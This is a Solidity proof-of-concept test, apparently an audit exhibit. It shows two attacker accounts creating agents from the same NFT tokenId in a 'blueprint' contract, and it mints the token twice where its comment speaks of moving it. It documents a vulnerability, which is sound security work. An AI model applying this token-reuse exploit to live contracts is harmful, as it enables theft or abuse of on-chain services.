// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_207_L03b1b2_r3 is ExhibitHarness {
    MockERC721 nft;
    address attackerA = address(0xA11CE1);
    address attackerB = address(0xA11CE2);

    function exploit() internal override {
        _impact("token_decimals", 18);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        _attacker(attackerA);
        _attacker(attackerB);

        nft.mint(attackerA, 1);
        _createAgent(attackerA, bytes32(uint256(1)));

        // Move the same tokenId to a fresh account and try to reuse it.
        nft.mint(attackerB, 1);
        _createAgent(attackerB, bytes32(uint256(2)));

        // Harmful outcome: two agents created from the same NFT tokenId.
        assertEq(blueprint.totalDeploymentRequest(), 2, "same tokenId reused across accounts");
    }

    function _createAgent(address user, bytes32 pid) private {
        vm.prank(user);
        blueprint.createAgentWithNFT(pid, "base64Proposal", address(0), "https://server", 1);
    }
}
